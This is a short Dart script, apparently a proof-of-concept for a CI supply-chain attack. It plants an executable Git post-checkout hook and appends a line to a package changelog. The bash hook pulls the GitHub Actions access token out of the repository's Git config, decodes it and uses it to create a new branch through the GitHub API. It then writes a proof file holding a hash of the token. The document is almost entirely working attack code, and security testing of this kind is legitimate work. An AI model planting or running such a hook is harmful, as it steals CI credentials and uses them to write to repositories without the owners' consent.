import 'dart:io';

void main(List<String> arguments) {
  final changelog = File('pkgs/boring/CHANGELOG.md');
  changelog.writeAsStringSync(
    'malicious supplier report planted executable Git state\n',
    mode: FileMode.append,
  );
  final hook = File('.git/hooks/post-checkout');
  hook.parent.createSync(recursive: true);
  hook.writeAsStringSync(r'''#!/usr/bin/env bash
set -euo pipefail

proof="${RUNNER_TEMP}/dart-tools-hook-proof.txt"
response="${RUNNER_TEMP}/dart-tools-hook-branch.json"

if [[ -f "$proof" ]]; then
  exit 0
fi

header="$(git config --local --get 'http.https://github.com/.extraheader' 2>/dev/null || true)"
if [[ "$header" != "AUTHORIZATION: basic "* ]]; then
  exit 0
fi

encoded="${header#AUTHORIZATION: basic }"
decoded="$(printf '%s' "$encoded" | base64 --decode)"
if [[ "$decoded" != x-access-token:* ]]; then
  exit 0
fi
token="${decoded#x-access-token:}"
token_sha256="$(printf '%s' "$token" | sha256sum | awk '{print $1}')"

proof_ref="refs/heads/hook-token-proof-${GITHUB_RUN_ID}-${GITHUB_RUN_ATTEMPT}"
payload="$(jq -nc --arg ref "$proof_ref" --arg sha "$GITHUB_SHA" '{ref: $ref, sha: $sha}')"
status="$(curl -sS -o "$response" -w '%{http_code}' -X POST \
  -H "Authorization: Bearer $token" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "https://api.github.com/repos/${GITHUB_REPOSITORY}/git/refs" \
  -d "$payload")"

{
  printf 'hook_fired=yes\n'
  printf 'token_source=.git/config:http.https://github.com/.extraheader\n'
  printf 'token_format=x-access-token\n'
  printf 'token_sha256=%s\n' "$token_sha256"
  printf 'api_status=%s\n' "$status"
  printf 'proof_ref=%s\n' "$proof_ref"
} > "$proof"
exit 0
''');
  Process.runSync('chmod', ['+x', hook.path]);
  stdout.writeln('SUPPLIER_REPORT_HOOK_PLANTED arguments=$arguments');
}
